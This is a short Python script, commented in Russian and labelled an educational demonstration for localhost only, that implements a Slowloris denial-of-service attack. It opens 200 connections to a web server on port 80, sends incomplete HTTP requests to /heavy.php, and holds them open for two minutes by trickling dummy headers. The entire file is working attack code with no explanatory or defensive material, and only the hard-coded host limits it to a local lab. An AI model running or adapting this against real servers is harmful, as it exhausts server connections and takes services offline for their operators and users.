#!/usr/bin/env python3
# Slowloris — учебная демонстрация. Только для http://localhost:80
import socket, time, sys

HOST, PORT, N = '127.0.0.1', 80, 200
socks = []

print(f'[+] Открываю {N} соединений к {HOST}:{PORT}')
for i in range(N):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        s.send(b'GET /heavy.php HTTP/1.1\r\n')
        s.send(b'Host: localhost\r\n')
        socks.append(s)
    except Exception as e:
        print(f'[-] {i}: {e}'); break
    if i % 20 == 0: print(f'    {i}...')

print('[+] Соединения открыты. Держу 120 сек (Ctrl+C для выхода).')
try:
    for _ in range(120):
        for s in socks:
            try: s.send(b'X-a: b\r\n')
            except: pass
        time.sleep(1)
except KeyboardInterrupt:
    pass
finally:
    for s in socks: s.close()
    print('\n[+] Все соединения закрыты')